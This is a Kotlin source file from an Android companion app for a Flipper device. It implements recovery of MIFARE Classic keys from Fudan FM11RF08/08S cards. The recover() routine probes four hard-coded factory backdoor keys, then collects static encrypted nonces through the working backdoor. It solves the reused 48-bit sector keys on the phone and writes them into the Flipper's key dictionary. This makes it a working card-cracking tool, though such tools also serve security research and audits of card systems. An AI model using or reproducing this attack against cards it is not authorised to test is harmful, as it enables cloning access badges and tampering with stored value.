package com.foxfw.companion

import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.heightIn
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.foxfw.companion.ui.Eyebrow
import com.foxfw.companion.ui.Fox
import com.foxfw.companion.ui.FoxCard
import com.foxfw.companion.ui.FoxMono
import com.foxfw.companion.ui.Pill
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext

/**
 * FM11RF08/08S backdoor key recovery (Teuwen / Quarkslab static-encrypted-nonce attack). Probes the
 * four Fudan factory backdoor keys on the Flipper (foxnfc read), then collects the per-sector static
 * encrypted nonces through the working backdoor (foxnfc isen) and recovers the reused 48-bit keys
 * on-phone with the bundled native solver (ChamCrypto.fm11rf08s). Mirrors FoxDen's FM11RF08S tab.
 * Requires FoxFW (foxnfc) on the Flipper, driven over the companion CLI bridge (BLE or USB).
 */
private val FM08_BACKDOOR = listOf("A396EFA4E24F", "A31667A8CEC1", "518B3354E760", "73B9836CF168")
private const val FM08_USER_DICT = "/ext/nfc/assets/mf_classic_dict_user.nfc"

private data class Fm08Key(val keyType: String, val keyHex: String)

@Composable
fun Fm11rf08sScreen(fle: FlipperBle, onClose: () -> Unit) {
    val scope = rememberCoroutineScope()
    val cli = remember { FlipperCli() }
    val results = remember { mutableStateListOf<Fm08Key>() }
    var running by remember { mutableStateOf(false) }
    var job by remember { mutableStateOf<Job?>(null) }
    var status by remember { mutableStateOf("Place an FM11RF08S card on the Flipper, then Recover.") }
    var busyDict by remember { mutableStateOf(false) }

    fun recover() {
        if (running) { job?.cancel(); running = false; status = "Stopped."; return }
        if (!ChamCrypto.available) { status = "The native key solver isn't available on this device."; return }
        if (!cli.connected) { status = "Connect the Flipper (Device tab) first."; return }
        running = true; results.clear()
        job = scope.launch(Dispatchers.IO) {
            CompanionLink.radioBusy = true
            try {
            withContext(Dispatchers.Main) { status = "Probing FM11RF08S backdoor keys…" }
            var bk: String? = null
            for (k in FM08_BACKDOOR) {
                val r = cli.exchange("foxnfc read 0 A $k", 5000)
                if (r == null) {
                    withContext(Dispatchers.Main) { status = "Couldn't reach the Flipper - reconnect it on the Device tab, then retry."; running = false }
                    return@launch
                }
                if (r.contains("FOXNFC:READ:")) { bk = k; break }
                if (r.contains("FOXNFC:ERR:NOCARD")) {
                    withContext(Dispatchers.Main) { status = "No card on the Flipper's HF antenna."; running = false }
                    return@launch
                }
                delay(800)
            }
            if (bk == null) {
                withContext(Dispatchers.Main) { status = "No backdoor — not an FM11RF08/08S chip."; running = false }
                return@launch
            }
            withContext(Dispatchers.Main) { status = "Collecting static encrypted nonces (backdoor $bk)…" }
            delay(600)
            val out = cli.exchange("foxnfc isen $bk", 45000) ?: ""
            var uid = 0; var haveUid = false
            val ntA = IntArray(16); val ntencA = IntArray(16); val parA = IntArray(16)
            val ntB = IntArray(16); val ntencB = IntArray(16); val parB = IntArray(16)
            for (raw in out.split("\n")) {
                val line = raw.trim()
                if (line.startsWith("FOXNFC:ISEN:UID:")) {
                    uid = line.removePrefix("FOXNFC:ISEN:UID:").trim().toLongOrNull(16)?.toInt() ?: 0
                    haveUid = true
                } else if (line.startsWith("FOXNFC:ISEN:") && !line.startsWith("FOXNFC:ISEN:DONE")) {
                    val p = line.split(":")
                    if (p.size >= 7) {
                        val sec = p[2].toIntOrNull() ?: -1
                        val kt = p[3]
                        val nt = p[4].toLongOrNull(16)?.toInt() ?: 0
                        val ntenc = p[5].toLongOrNull(16)?.toInt() ?: 0
                        val par = p[6].toIntOrNull(16) ?: 0
                        if (sec in 0..15) {
                            if (kt == "A") { ntA[sec] = nt; ntencA[sec] = ntenc; parA[sec] = par }
                            else if (kt == "B") { ntB[sec] = nt; ntencB[sec] = ntenc; parB[sec] = par }
                        }
                    }
                }
            }
            if (!haveUid) {
                withContext(Dispatchers.Main) { status = "No nonces collected — is it really an FM11RF08S?"; running = false }
                return@launch
            }
            withContext(Dispatchers.Main) { status = "Solving reused keys (threshold 3 sectors)…" }
            val keysA = ChamCrypto.fm11rf08s(uid, ntA, ntencA, parA, 3) ?: LongArray(0)
            val keysB = ChamCrypto.fm11rf08s(uid, ntB, ntencB, parB, 3) ?: LongArray(0)
            withContext(Dispatchers.Main) {
                keysA.forEach { results.add(Fm08Key("A", "%012X".format(it and 0xFFFFFFFFFFFFL))) }
                keysB.forEach { results.add(Fm08Key("B", "%012X".format(it and 0xFFFFFFFFFFFFL))) }
                running = false
                status = if (results.isEmpty())
                    "No reused key recovered (needs a key shared across ≥3 sectors)."
                else "Recovered ${results.size} key(s) via the FM11RF08S backdoor."
            }
            } finally { CompanionLink.radioBusy = false }
        }
    }

    fun addToDict() {
        if (results.isEmpty() || busyDict) return
        busyDict = true; status = "Updating the user dictionary…"
        scope.launch {
            try {
                val existing = fle.storageRead(FM08_USER_DICT)?.toString(Charsets.UTF_8) ?: ""
                val have = existing.split("\n").map { it.trim().uppercase() }.filter { it.isNotEmpty() }.toMutableSet()
                val add = results.map { it.keyHex.uppercase() }.distinct().filter { it !in have }
                if (add.isEmpty()) { status = "Those keys are already in the dictionary."; return@launch }
                fle.storageMkdir("/ext/nfc/assets")
                val merged = buildString {
                    append(existing.trimEnd('\n'))
                    if (existing.isNotBlank()) append("\n")
                    append(add.joinToString("\n")); append("\n")
                }.trimStart('\n')
                val ok = fle.storageWrite(FM08_USER_DICT, merged.toByteArray(), null)
                status = if (ok) "Added ${add.size} new key(s) to the user dictionary."
                else "Couldn't write the dictionary (is the Flipper on its desktop?)."
            } catch (e: Exception) { status = "Dictionary update failed: ${e.message}" } finally { busyDict = false }
        }
    }

    Column(
        Modifier.fillMaxWidth().verticalScroll(rememberScrollState())
            .padding(start = 16.dp, end = 16.dp, top = 2.dp, bottom = 20.dp),
        verticalArrangement = Arrangement.spacedBy(12.dp),
    ) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            Column(Modifier.weight(1f)) {
                Text("FM11RF08S", color = Fox.fg, fontSize = 17.sp, fontWeight = FontWeight.SemiBold)
                Eyebrow("FUDAN BACKDOOR · KEY RECOVERY")
            }
            Pill(if (cli.connected) "FLPR" else "offline", if (cli.connected) Fox.live else Fox.muted,
                if (cli.connected) Fox.liveDim else Fox.line)
        }

        FoxCard {
            Text("Exploits the Fudan FM11RF08/08S factory backdoor (Teuwen / Quarkslab). The Flipper " +
                "probes the four backdoor keys, collects the static encrypted nonces, and the phone " +
                "recovers any key reused across ≥3 sectors. Needs FoxFW on the Flipper.",
                color = Fox.faint, fontFamily = FoxMono, fontSize = 10.sp, lineHeight = 14.sp)
        }

        CrackBtn(if (running) "■ Stop" else "⚡ Recover keys", Modifier.fillMaxWidth(), accent = true) { recover() }

        Text(status, color = Fox.faint, fontFamily = FoxMono, fontSize = 11.sp, lineHeight = 15.sp)

        if (results.isNotEmpty()) FoxCard(modifier = Modifier.fillMaxWidth()) {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Eyebrow("RECOVERED KEYS"); Spacer(Modifier.width(8.dp))
                    Text("${results.size}", color = Fox.fg, fontFamily = FoxMono, fontSize = 12.sp)
                }
                Column(Modifier.heightIn(max = 220.dp).verticalScroll(rememberScrollState()), verticalArrangement = Arrangement.spacedBy(1.dp)) {
                    results.forEach { k ->
                        Text("key ${k.keyType}   ${k.keyHex}", color = Fox.amber, fontFamily = FoxMono, fontSize = 12.sp)
                    }
                }
                CrackBtn(if (busyDict) "…" else "Add to dictionary", Modifier.fillMaxWidth(), accent = false) { addToDict() }
            }
        }
    }
}

@Composable
private fun CrackBtn(label: String, modifier: Modifier = Modifier, accent: Boolean, onClick: () -> Unit) {
    Box(
        modifier.clip(RoundedCornerShape(10.dp))
            .background(if (accent) Fox.amberDim else Color.Transparent)
            .border(1.dp, if (accent) Fox.amber else Fox.line, RoundedCornerShape(10.dp))
            .clickable { onClick() }.padding(vertical = 12.dp),
        contentAlignment = Alignment.Center,
    ) { Text(label, color = if (accent) Fox.amber else Fox.fg, fontFamily = FoxMono, fontSize = 13.sp) }
}
